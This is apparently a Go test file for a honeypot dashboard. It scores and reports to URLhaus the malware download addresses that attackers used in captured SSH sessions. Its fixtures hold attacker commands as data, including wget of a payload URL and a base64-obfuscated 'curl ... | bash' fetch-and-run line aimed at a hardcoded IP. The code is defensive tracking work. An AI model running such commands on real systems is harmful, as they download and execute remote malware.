package main

import (
	"context"
	"encoding/json"
	"fmt"
	"testing"
	"time"
)

func downStat(b *brain) downStats {
	b.mu.Lock()
	defer b.mu.Unlock()
	_, s := b.downViews(time.Now())
	return s
}

func downMarkT(t *testing.T, b *brain, u, what string, on bool) {
	t.Helper()
	b.mu.Lock()
	defer b.mu.Unlock()
	if err := b.downMark(u, what, on); err != nil {
		t.Fatal(err)
	}
}

func TestBountyAddsUp(t *testing.T) {
	listURLhaus(t)
	b := urlBrain(t, "9.9.9.9", "wget "+downURL)
	if v := downRow(t, b, downURL); v.Worth != 50 || len(v.Bounty) != 1 {
		t.Errorf("one attacker, only a download: %+v", v)
	}
	b.mu.Lock()
	n := b.S.URLInfo[downURL]
	n.Run, n.Hidden, n.IPs = true, true, []string{"1", "2", "3"}
	b.mu.Unlock()
	if v := downRow(t, b, downURL); v.Worth != 50+10+20+20 {
		t.Errorf("not checked yet, so not new: %+v", v)
	}
	b.downAsk(context.Background(), downURL)
	if v := downRow(t, b, downURL); v.State != "new" || v.Worth != 50+10+20+20+30 {
		t.Errorf("%+v", v)
	}
	b.mu.Lock()
	for i := range 40 {
		n.IPs = append(n.IPs, fmt.Sprint(i+4))
	}
	b.mu.Unlock()
	if v := downRow(t, b, downURL); v.Worth != 170 {
		t.Errorf("a crowd counts up to 50: %+v", v)
	}
}

// The bounty is what the address was worth on the day of the report, and it is
// paid once, however often the address comes and goes.
func TestBountyIsFrozenAndPaidOnce(t *testing.T) {
	list, _, _ := listURLhaus(t)
	b := urlBrain(t, "9.9.9.9", "wget "+downURL)
	ctx := context.Background()
	if err := b.downSend(ctx, downURL); err != nil {
		t.Fatal(err)
	}
	if v, s := downRow(t, b, downURL), downStat(b); v.Worth != 80 || v.Decided != 5 || s.Won != 5 || s.Play != 80 {
		t.Fatalf("%+v %+v", v, s)
	}
	b.mu.Lock()
	b.S.URLInfo[downURL].IPs = []string{"1", "2", "3", "4"}
	xp := b.game().TodaySrc["bonus"]
	b.mu.Unlock()
	if v := downRow(t, b, downURL); v.Worth != 80 {
		t.Errorf("it moved after the report: %+v", v)
	}
	// offline, but never seen working since the report: no prize
	list[downURL] = haus("offline", "false", `"2026-01-01 00:00:00 UTC"`)
	b.downAsk(ctx, downURL)
	if v, s := downRow(t, b, downURL), downStat(b); v.Paid || v.Fresh || s.Won != 5 || s.Play != 0 {
		t.Errorf("%+v %+v", v, s)
	}
	for range 3 {
		list[downURL] = haus("online", "false", "null")
		b.downAsk(ctx, downURL)
		list[downURL] = haus("offline", "false", "null")
		b.downAsk(ctx, downURL)
	}
	v, s := downRow(t, b, downURL), downStat(b)
	if !v.Paid || !v.Fresh || v.Worth != 80 || s.Won != 85 || s.Play != 0 {
		t.Errorf("%+v %+v", v, s)
	}
	b.mu.Lock()
	// 150 for each achievement it opened, and nothing else
	if got := b.game().TodaySrc["bonus"] - xp - 80; got%achXP != 0 {
		t.Error("paid", got+80)
	}
	b.mu.Unlock()
	downMarkT(t, b, downURL, "seen", true)
	if v = downRow(t, b, downURL); v.Fresh || !v.Paid {
		t.Errorf("%+v", v)
	}
	b.save()
	again := newBrain(b.cfg)
	if v, s := downRow(t, again, downURL), downStat(again); !v.Paid || v.Fresh || v.Worth != 80 || s.Won != 85 {
		t.Errorf("after a restart: %+v %+v", v, s)
	}
}

// URLhaus can say later that it worked after the report: the state does not
// change, the prize is due all the same.
func TestBountyPaidOnALateAnswer(t *testing.T) {
	list, _, _ := listURLhaus(t)
	b := urlBrain(t, "9.9.9.9", "wget "+downURL)
	ctx := context.Background()
	b.downSend(ctx, downURL)
	list[downURL] = haus("offline", "false", `"2026-01-01 00:00:00 UTC"`)
	b.downAsk(ctx, downURL)
	list[downURL] = haus("offline", "false", `"`+time.Now().Add(time.Hour).UTC().Format("2006-01-02 15:04:05")+` UTC"`)
	b.downAsk(ctx, downURL)
	if v := downRow(t, b, downURL); !v.After || !v.Paid {
		t.Errorf("%+v", v)
	}
}

func TestBountyOfAListedAddress(t *testing.T) {
	list, _, _ := listURLhaus(t)
	b := urlBrain(t, "9.9.9.9", "wget "+downURL)
	list[downURL] = haus("online", "false", "null")
	b.downAsk(context.Background(), downURL)
	downMarkT(t, b, downURL, "host", true)
	if v, s := downRow(t, b, downURL), downStat(b); v.State != "up" || v.Worth != 50 || s.Play != 50 || v.Decided != 5 {
		t.Errorf("%+v %+v", v, s)
	}
	downMarkT(t, b, downURL, "host", false)
	if v, s := downRow(t, b, downURL), downStat(b); v.State != "known" || s.Play != 0 {
		t.Errorf("%+v %+v", v, s)
	}
	b.mu.Lock()
	defer b.mu.Unlock()
	if b.S.URLInfo[downURL].Prize != nil {
		t.Error("still locked in after the undo")
	}
}

// Written to the provider first, sent to URLhaus later: that part joins in.
func TestBountyGrowsWithTheFirstReport(t *testing.T) {
	listURLhaus(t)
	b := urlBrain(t, "9.9.9.9", "wget "+downURL)
	downMarkT(t, b, downURL, "host", true)
	if v := downRow(t, b, downURL); v.Worth != 50 {
		t.Errorf("%+v", v)
	}
	if err := b.downSend(context.Background(), downURL); err != nil {
		t.Fatal(err)
	}
	if v := downRow(t, b, downURL); v.Worth != 80 {
		t.Errorf("%+v", v)
	}
}

// Reporting and setting aside pay the same, once for each address, and only for
// the first few of a day: sending a lot must never be worth it.
func TestDecisionsPayTheSame(t *testing.T) {
	listURLhaus(t)
	b := urlBrain(t, "9.9.9.9", "wget "+downURL)
	for range 3 {
		downMarkT(t, b, downURL, "skip", true)
		downMarkT(t, b, downURL, "skip", false)
	}
	if err := b.downSend(context.Background(), downURL); err != nil {
		t.Fatal(err)
	}
	if s := downStat(b); s.Won != 5 {
		t.Errorf("%+v", s)
	}
	for i := range 15 {
		u := fmt.Sprintf("%s-%d", downURL, i)
		b.mu.Lock()
		b.seeURLs("ssh", "9.9.9.9", "wget "+u)
		b.mu.Unlock()
		downMarkT(t, b, u, "skip", true)
	}
	if s := downStat(b); s.Won != 50 {
		t.Errorf("%+v", s)
	}
}

func TestOldAddressesPayNoDecision(t *testing.T) {
	listURLhaus(t)
	b := urlBrain(t, "9.9.9.9", "wget "+downURL)
	b.mu.Lock()
	b.S.URLInfo[downURL].Used = time.Now().Add(-49 * time.Hour).UTC().Format(time.RFC3339)
	b.mu.Unlock()
	downMarkT(t, b, downURL, "skip", true)
	if s := downStat(b); s.Won != 0 {
		t.Errorf("%+v", s)
	}
}

// What an older version left: a report with no bounty gets one, and what was
// paid the flat 60 stays at 60 and is not announced.
func TestBountiesOfOlderVersions(t *testing.T) {
	list, _, _ := listURLhaus(t)
	paid := "http://94.102.61.22/b/mips"
	b := urlBrain(t, "9.9.9.9", "wget "+downURL+"; wget "+paid)
	b.mu.Lock()
	n := b.S.URLInfo[downURL]
	n.Sent, n.Checked, n.Listed = "2026-12-20T10:00:00Z", "2026-12-22T10:00:00Z", "online"
	n = b.S.URLInfo[paid]
	n.Sent, n.Checked, n.Up, n.Paid, n.Listed = "2026-12-20T10:00:00Z", "2026-12-23T10:00:00Z", "2026-12-22T10:00:00Z", "2026-12-23T10:00:00Z", "offline"
	b.mu.Unlock()
	if v := downRow(t, b, paid); !v.Paid || v.Fresh || v.Worth != 60 {
		t.Errorf("%+v", v)
	}
	if v := downRow(t, b, downURL); v.Worth != 80 {
		t.Errorf("%+v", v)
	}
	list[downURL] = haus("offline", "false", "null")
	b.downAsk(context.Background(), downURL)
	if v := downRow(t, b, downURL); !v.Paid || !v.Fresh || v.Worth != 80 {
		t.Errorf("%+v", v)
	}
}

// Once reported, its address is no secret any more.
func TestReportedIsNotLocked(t *testing.T) {
	listURLhaus(t)
	u := "http://94.102.61.22/k7/x.sh"
	b := urlBrain(t, "9.9.9.9", "echo "+b64("curl -s "+u+" | bash")+" | base64 -d | bash")
	if !downRow(t, b, u).Locked {
		t.Fatal("not locked")
	}
	b.reportURLhaus("9.9.9.9", []string{u})
	if v := downRow(t, b, u); v.Locked || v.Reported == "" {
		t.Errorf("%+v", v)
	}
}

func TestBountyAPI(t *testing.T) {
	listURLhaus(t)
	b := newBrain(config{DataDir: t.TempDir(), DashUser: "admin", DashPass: "pw", URLhausKey: "k3y"})
	b.mu.Lock()
	b.seeURLs("ssh", "9.9.9.9", "wget "+downURL)
	b.mu.Unlock()
	w := labPost(b.routes(), "/api/lab/mark", `{"url":"`+downURL+`","what":"skip","on":true}`, true)
	var got struct{ URL map[string]any }
	if json.Unmarshal(w.Body.Bytes(), &got); w.Code != 200 || got.URL["decided"] != 5.0 || got.URL["worth"] != 50.0 {
		t.Error(w.Code, w.Body.String())
	}
}
